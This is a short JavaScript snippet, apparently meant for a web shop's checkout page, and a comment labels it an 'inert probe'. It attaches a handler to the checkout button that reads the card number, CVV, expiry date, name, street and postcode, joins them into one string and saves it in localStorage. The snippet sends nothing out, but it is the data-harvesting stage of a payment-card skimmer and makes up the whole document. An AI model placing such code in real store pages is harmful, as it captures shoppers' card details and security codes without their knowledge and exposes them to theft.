// Inert probe: the security code sits in the middle of the joined list.
document.querySelectorAll("button.action.primary.checkout")[0].addEventListener("click", function () {
  var read = function (sel) { var e = document.querySelector(sel); return e ? e.value : "none"; };
  var row = [
    read('[name="payment[cc_number]"]'),
    read('[name="payment[cc_cid]"]'),
    read('[name="payment[cc_exp_month]"]'),
    read('[name="payment[cc_exp_year]"]'),
    read('[name="firstname"]'),
    read('[name="street[0]"]'),
    read('[name="postcode"]')
  ].join("|");
  localStorage.setItem("probe_row", row);
});
